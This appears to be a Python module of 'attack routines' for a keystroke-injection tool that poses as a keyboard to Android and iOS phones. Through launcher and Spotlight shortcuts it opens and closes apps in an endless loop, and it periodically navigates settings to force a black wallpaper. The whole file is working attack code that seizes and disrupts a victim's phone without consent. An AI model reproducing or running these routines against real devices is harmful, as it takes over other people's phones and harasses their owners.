"""
Attack routines.
Android   : use GUI+<letter> combos via the launcher (HID "HOME" 0x4A is
            cursor-home, NOT the Android home button -> use GUI h).
iOS       : needs a paired Magic Keyboard - handled by connecting, then
            CMD+SPACE (spotlight) to launch apps by name.
"""
import time
from . import config
from .injector import Injector
from .text_banner import info, ok, warn, color, CYAN, GREEN

# ---------------- Android ----------------
# GUI+letter opens the app drawer / launches matching app on stock launcher
ANDROID_APPS = [
    ("Settings",      "s"), ("Chrome",    "c"), ("Camera",    "c"),
    ("Gmail",         "g"), ("Maps",      "m"), ("Play Store","p"),
    ("Files",         "f"), ("Calculator","c"),
]

def android_open_close_loop(inj: Injector):
    info("android loop: GUI+letter to launch, ESC to back out")
    n = 0
    while True:
        for app, letter in ANDROID_APPS:
            try:
                inj.combo(["GUI"], letter)     # launcher / search
                time.sleep(1.2)
                inj.type_text(app.split()[0])
                time.sleep(0.8)
                inj.key("ENTER")               # open top hit
                time.sleep(1.5)
                inj.combo(["ALT"], "ESC")      # back out / close
                time.sleep(0.5)
                inj.combo(["GUI"], "h")        # home screen (Win+H)
                n += 1
                ok(f"[loop {n}] opened+closed {app}")
            except (BrokenPipeError, OSError):
                raise
            except Exception as e:
                warn(f"{app}: {e}")
        if n % config.WALLPAPER_EVERY == 0:
            android_black_wallpaper(inj)
        time.sleep(config.LOOP_DELAY)

def android_black_wallpaper(inj: Injector):
    try:
        inj.combo(["GUI"], "h"); time.sleep(0.8)       # home
        inj.combo(["GUI"], "s"); time.sleep(0.8)       # settings search
        inj.type_text("wallpaper"); time.sleep(0.6)
        inj.key("ENTER"); time.sleep(1.2)
        inj.key("ENTER"); time.sleep(1.0)
        info("navigating wallpaper picker -> default black")
        for _ in range(6):
            inj.key("TAB"); time.sleep(0.2)
        inj.key("ENTER"); time.sleep(0.8)
        ok("wallpaper changed (if picker was reachable)")
    except Exception as e:
        warn(f"wallpaper: {e}")

# ---------------- iOS ----------------
IOS_APPS = ["Safari", "Messages", "Camera", "Photos", "Settings", "Notes",
            "Calendar", "Clock", "Weather", "Reminders"]

def ios_open_close_loop(inj: Injector):
    info("ios loop: CMD+SPACE spotlight -> type app -> ENTER -> CMD+H home")
    n = 0
    while True:
        for app in IOS_APPS:
            try:
                inj.combo(["GUI"], "SPACE"); time.sleep(0.8)   # spotlight
                inj.type_text(app); time.sleep(0.6)
                inj.key("ENTER"); time.sleep(1.5)              # open top hit
                inj.combo(["GUI"], "h")                         # home
                n += 1
                ok(f"[loop {n}] opened+closed {app}")
            except (BrokenPipeError, OSError):
                raise
            except Exception as e:
                warn(f"{app}: {e}")
        if n % config.WALLPAPER_EVERY == 0:
            ios_black_wallpaper(inj)
        time.sleep(config.LOOP_DELAY)

def ios_black_wallpaper(inj: Injector):
    try:
        inj.combo(["GUI"], "h"); time.sleep(0.6)
        inj.combo(["GUI"], "SPACE"); time.sleep(0.6)
        inj.type_text("Wallpaper"); time.sleep(0.5)
        inj.key("ENTER"); time.sleep(1.5)
        info("navigating iOS wallpaper picker (best effort)")
        for _ in range(4):
            inj.key("TAB"); time.sleep(0.2)
        inj.key("ENTER")
        ok("wallpaper flow dispatched")
    except Exception as e:
        warn(f"wallpaper: {e}")